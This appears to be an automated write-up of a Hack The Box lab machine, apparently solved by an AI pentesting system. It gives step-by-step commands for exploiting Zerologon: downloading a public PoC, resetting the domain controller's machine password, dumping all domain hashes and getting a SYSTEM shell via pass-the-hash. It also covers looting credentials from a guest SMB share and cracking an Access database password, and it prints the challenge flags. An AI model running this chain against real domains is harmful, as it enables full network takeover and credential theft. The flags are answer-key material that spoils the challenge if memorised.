# RetroTwo (HTB machine 685)

- **Difficulty** 39 (Easy), Windows
- **Started** 2026-11-27T01:50:00Z, IP `10.129.138.28`
- **ArTeX task** 87
- **User flag** `5117f208a0d3c9d7d3e932f4c01ec5d8` — accepted
- **Root flag** `cb462daa07d7539de053bb9308658759` — accepted
- **Outcome** solved (timeout after 20m)

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 123 blobs referencing `10.129.138.28`.
- ArTeX task `87`; local task DB status `created`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Zerologon (CVE-2020-1472) on the Windows Server 2008 R2 domain controller BLN01.retro2.vl (10.129.138.28) let an unauthenticated attacker reset the DC machine account password to empty, DCSync NTDS.dit, recover the domain Administrator NT hash, and execute as SYSTEM to read both flags. (finding #170, `cve-2020-1472 zerologon (DC machine account password reset)`)
  - **medium** — The guest-readable SMB share Public on 10.129.138.28 exposes staff.accdb, an Access 2010 AES-encrypted database whose password is the trivial rockyou entry "<password omitted>"; the DB's VBA module holds valid AD credentials retro2.vl\ldapreader:<redacted>, which authenticate over SMB. (finding #171, `exposed credentials via guest SMB share + weak Office database password`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.28 — BLN01 / BLN01.retro2.vl, DC of domain retro2.vl, Windows Server 2008 R2 (build 6.1.7601 per DNS service banner). (finding #170)
- Service: Netlogon RPC (MS-NRPC) over the DC's \PIPE\netlogon, reached via SMB/RPC on TCP 445/135; DC also exposes 53, 88, 389, 464, 593, 636, 3268, 3269, 5722, 9389. (finding #170)
- Vulnerable component: netlogon.dll ComputeNetlogonCredential — AES-CFB8 with a fixed all-zero IV, allowing a ~1/256-per-attempt probability of a zeroed client challenge/credential match (brute-forced by retrying). (finding #170)
- Affected identity: machine account BLN01$ (its password was overwritten with an empty one by this test). (finding #170)
- Host: 10.129.138.28 — BLN01.retro2.vl / retro2.vl, Windows Server 2008 R2 SP1 DC (SMB signing required, SMBv1 available). (finding #171)
- Interface: SMB (TCP 445/139), \\10.129.138.28\Public, directory DB. (finding #171)
- Object: Public\DB\staff.accdb (876,544 bytes, mtime 2024-08-17 14:30:19). (finding #171)
- Credential: AD account retro2.vl\ldapreader (RID 1130). (finding #171)
- Reference level: Public share ACL/guest access; database encryption password policy; VBA module (Staff) content. (finding #171)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #170 (critical, `cve-2020-1472 zerologon (DC machine account password reset)`) — Zerologon (CVE-2020-1472) on the Windows Server 2008 R2 domain controller BLN01.retro2.vl (10.129.138.28) let an unauthenticated attacker reset the DC machine account password to empty, DCSync NTDS.dit, recover the domain Administrator NT hash, and execute as SYSTEM to read both flags.**
- **Enumeration / affected scope:** (1) Asset: 10.129.138.28 — BLN01 / BLN01.retro2.vl, DC of domain retro2.vl, Windows Server 2008 R2 (build 6.1.7601 per DNS service banner). (2) Service: Netlogon RPC (MS-NRPC) over the DC's \PIPE\netlogon, reached via SMB/RPC on TCP 445/135; DC also exposes 53, 88, 389, 464, 593, 636, 3268, 3269, 5722, 9389. (3) Vulnerable component: netlogon.dll ComputeNetlogonCredential — AES-CFB8 with a fixed all-zero IV, allowing a ~1/256-per-attempt probability of a zeroed client challenge/credential match (brute-forced by retrying). (4) Affected identity: machine account BLN01$ (its password was overwritten with an empty one by this test).
- **Attack path:** The domain controller BLN01.retro2.vl (10.129.138.28, Windows Server 2008 R2) is unpatched for CVE-2020-1472 ("Zerologon"). An unauthenticated attacker on the network can abuse the Netlogon secure-channel authentication (AES-CFB8 with an all-zero IV/client challenge) to reset the DC machine account password <password omitted> to an empty string in ~1 attempt, then DCSync the whole NTDS.dit, recover the domain Administrator NT hash (and krbtgt), and execute commands as SYSTEM — which was used here to read both challenge flags.
- **Key reproduction steps:** (1) Confirm the DC ports are reachable (SMB/RPC are enough): nmap --noproxy '*' -Pn -sT -p 135,445,88,389 10.129.138.28 → 88/389/445/135 open; hostname BLN01, domain retro2.vl. (2) Fetch the public PoC (dirkjanm/CVE-2020-1472): curl -sS -o cve-2020-1472-exploit.py https://raw.githubusercontent.com/dirkjanm/CVE-2020-1472/master/cve-2020-1472-exploit.py (3) Reset BLN01$ to an empty password (unauthenticated): python3 cve-2020-1472-exploit.py BLN01 10.129.138.28 → Target vulnerable, changing account password to empty string / Result: 0 / Exploit complete! (4) DCSync the domain using the now passwordless machine account: /usr/local/bin/secretsdump.py -just-dc -no-pass <password omitted>' → dumps all 26 accounts including Administrator:500:...:<hex omitted>::: and krbtgt:502:.... (5) Pass-the-hash to a SYSTEM shell and read the flags: /usr/local/bin/wmiexec.py -hashes <hex omitted>:<hex omitted> administrator@10.129.138.28 'cmd.exe /c "type C:\user.txt & echo ---ROOT--- & type C:\Users\Administrator\Desktop\root.txt"' → <hex omitted>---ROOT---<hex omitted>
- **Outcome / measured impact:** Proof basis: executed live against the target from the assessment container. Zerologon reset: 1 of 1 exploit runs returned Result: 0 / Target vulnerable, changing account password to empty string — success rate 1/1. DCSync: 26 of 26 domain accounts dumped in one secretsdump.py -just-dc -no-pass run (Administrator, Guest, krbtgt, admin, 20 named staff accounts, inventory, ldapreader) — 26 hashes recovered. Code execution: wmiexec.py pass-the-hash as administrator succeeded and returned 2 of 2 target files (C:\user.txt and C:\Users\Administrator\Desktop\root.txt). Net effect: 0 credentials required at the start → 26 domain hashes + DC SYSTEM shell at the end. No defense blocked any step: no SMB signing enforcement, no machine-account-password rotation after the reset, no Netlogon enforcement mode (FullSecureChannelProtection absent on this 2008 R2 host).

**Finding #171 (medium, `exposed credentials via guest SMB share + weak Office database password`) — The guest-readable SMB share Public on 10.129.138.28 exposes staff.accdb, an Access 2010 AES-encrypted database whose password is the trivial rockyou entry "<password omitted>"; the DB's VBA module holds valid AD credentials retro2.vl\ldapreader:<redacted>, which authenticate over SMB.**
- **Enumeration / affected scope:** (1) Host: 10.129.138.28 — BLN01.retro2.vl / retro2.vl, Windows Server 2008 R2 SP1 DC (SMB signing required, SMBv1 available). (2) Interface: SMB (TCP 445/139), \\10.129.138.28\Public, directory DB. (3) Object: Public\DB\staff.accdb (876,544 bytes, mtime 2024-08-17 14:30:19). (4) Credential: AD account retro2.vl\ldapreader (RID 1130). (5) Reference level: Public share ACL/guest access; database encryption password policy; VBA module (Staff) content.
- **Attack path:** The domain controller BLN01.retro2.vl (10.129.138.28) exposes a custom SMB share Public to unauthenticated/guest users. Inside it, DB\staff.accdb (876,544 bytes) is an Office 2010/2013 AES-encrypted Access database whose password is the single rockyou entry <password omitted>; the database's Staff VBA module stores the plaintext domain credential retro2.vl\ldapreader:<redacted>, which authenticates to the DC over SMB. In short: anonymous network access → database decryption → valid Active Directory credentials (authenticated domain foothold).
- **Key reproduction steps:** (1) Enumerate shares as guest (no password): smbclient -L //10.129.138.28 -N -U 'guest%' -m SMB2 (2) Recurse the custom share and download the database: smbclient //10.129.138.28/Public -N -U 'guest%' -m SMB2 -c 'recurse ON; ls' smbclient //10.129.138.28/Public -N -U 'guest%' -m SMB2 -c 'cd DB; get staff.accdb' (3) Confirm it is an encrypted Access file (header contains Standard ACE DB, offset 732 contains the ECMA-376 <encryption> element with spinCount="100000", hashAlgorithm="SHA512", cipherAlgorithm="AES", keyBits="256"). (4) Derive the Office hash directly from this instance's header ($office$*2013*... below) and crack it with rockyou (hashcat -m 9600) → password <password omitted> (5) Open the encrypted DB with <password omitted>: java -cp "<jackcess-encrypt classpath>" L.java staff.accdb <password omitted> → prints TABLE: StaffMembers; the same command with wrongpass fails with InvalidCredentialsException. (6) Use the credential found in the Staff module against SMB: smbclient.py 'retro2.vl/ldapreader:<password omitted>10.129.138.28' # shares + use Public + ls (7) Cross-check the password against the domain object (optional): MD4(UTF-16LE("<password omitted>")) = <hex omitted> matches ldapreader's NTLM hash from the DC credential dump.
- **Outcome / measured impact:** 1 of 1 custom non-default shares (Public) was enumerable and readable as guest (the 5 standard shares — ADMIN$, C$, IPC$, NETLOGON, SYSVOL — were also listed, but guest was denied on NETLOGON/SYSVOL). 1 of 1 file in \DB was downloaded anonymously: staff.accdb, 876,544 bytes (SHA-verifiable local copy identical in size to the server listing). 1 password recovered: <password omitted> — one dictionary entry. It was verified live against this instance's file: jackcess-encrypt opens the DB with <password omitted> (TABLE: StaffMembers) and rejects a control password with InvalidCredentialsException: Incorrect password provided. 1 set of AD credentials recovered and authenticated: retro2.vl\ldapreader:<redacted> logged on over SMB and listed all 6 shares and browsed \\10.129.138.28\Public. Cryptographic linkage: MD4(UTF-16LE("<password omitted>")) = <hex omitted>, which is exactly the NTLM hash recorded for retro2.vl\ldapreader (RID 1130) in the DC's DCSync dump, proving the password belongs to the domain object and is not a local/typo credential. 0 rows in the StaffMembers table — the secret is in the VBA module, not in table data (so a superficial "empty table" review would miss it).

### Privilege escalation

- **Finding #170 (critical) — Zerologon (CVE-2020-1472) on the Windows Server 2008 R2 domain controller BLN01.retro2.vl (10.129.138.28) let an unauthenticated attacker reset the DC machine account password to empty, DCSync NTDS.dit, recover the domain Administrator NT hash, and execute as SYSTEM to read both flags.:** The domain controller BLN01.retro2.vl (10.129.138.28, Windows Server 2008 R2) is unpatched for CVE-2020-1472 ("Zerologon"). An unauthenticated attacker on the network can abuse the Netlogon secure-channel authentication (AES-CFB8 with an all-zero IV/client challenge) to reset the DC machine account password <password omitted> to an empty string in ~1 attempt, then DCSync the whole NTDS.dit, recover the domain Administrator NT hash (and krbtgt), and execute commands as SYSTEM — which was used here to read both challenge flags.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 685).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=87` has status `created`.
- Findings recorded for this task: 2 (finding IDs #170, #171).

### Source references

- Queue entry: `notes/queue.json` (id 685, slug `retrotwo-685`, state `solved`, retired `true`).
- Task record: `data/tasks/87/` (36 files; task name `HTB RetroTwo (10.129.138.28)`).
- Local ARTEX task DB findings: #170, #171.
- Captured transcripts: `data/transcripts/conv-171.jsonl`, `data/transcripts/conv-172.jsonl`, `data/transcripts/exp87-planner.jsonl`, `data/transcripts/exp87-worker-i1133.jsonl`, `data/transcripts/exp87-worker-i1140.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 123 blobs referencing `10.129.138.28`.
- Historical ARTEX run log: `.work/logs/box-685.log` (main checkout).

### Evidence gaps

- The ARTEX task hit the 20-minute budget and was paused (`timeout after 20m`); flags were accepted by outer run bookkeeping rather than by ARTEX goal completion.
